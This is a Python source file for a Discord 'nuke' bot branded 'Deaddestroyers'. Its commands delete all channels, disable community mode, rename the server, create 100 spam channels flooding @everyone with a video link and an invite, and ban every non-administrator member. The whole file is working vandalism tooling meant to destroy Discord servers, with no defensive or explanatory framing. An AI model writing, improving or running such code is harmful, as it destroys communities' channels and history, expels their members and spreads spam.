# khs x xyte 
import discord
from discord.ext import commands
import aiohttp
import asyncio

intents = discord.Intents.all()
bot = commands.Bot(command_prefix=".", intents=intents)

@bot.command()
async def nuke(ctx):
    await ctx.message.delete()
    guild = ctx.guild

    async def dd_delete_channels():
        tasks = []
        for channel in guild.channels:
            if isinstance(channel, (discord.TextChannel, discord.VoiceChannel, discord.CategoryChannel)):
                tasks.append(channel.delete())
        await asyncio.gather(*tasks, return_exceptions=True)

    async def dd_disable_community():
        try:
            await guild.edit(community=False)
        except:
            pass

    async def dd_change_server_name():
        try:
            await guild.edit(name="Nuked By Deaddestroyers")
        except:
            pass

    async def dd_create_channels():
        tasks = []
        for _ in range(100):
            tasks.append(guild.create_text_channel("nuked-by-deaddestroyers"))
        await asyncio.gather(*tasks, return_exceptions=True)
        await asyncio.sleep(0.7)

    async def dd_spam_channels():
        await asyncio.sleep(4)
        async def spam(channel):
            for _ in range(10):
                try:
                    await channel.send("@everyone https://files.catbox.moe/madsm2.mp4\nYour server is Nuked by DD lol\ndiscord.gg/ixi")
                except:
                    pass
        await asyncio.gather(*(spam(channel) for channel in guild.text_channels), return_exceptions=True)
        await asyncio.sleep(0.7)

    await dd_delete_channels()
    await dd_disable_community()
    await dd_change_server_name()
    await dd_create_channels()
    await dd_spam_channels()

@bot.command()
async def banall(ctx):
    await ctx.message.delete()
    guild = ctx.guild
    
    tasks = []
    for member in guild.members:
        if member != ctx.author and member != bot.user and not member.guild_permissions.administrator:
            try:
                tasks.append(member.ban(reason="made by pansi"))
            except:
                pass
    await asyncio.gather(*tasks, return_exceptions=True)

@bot.command()
async def delchannels(ctx):
    await ctx.message.delete()
    guild = ctx.guild
    
    tasks = []
    for channel in guild.channels:
        if isinstance(channel, (discord.TextChannel, discord.VoiceChannel, discord.CategoryChannel)):
            tasks.append(channel.delete())
    await asyncio.gather(*tasks, return_exceptions=True)

@bot.command()
async def ping(ctx):
    await ctx.send("pong")

bot.run("")
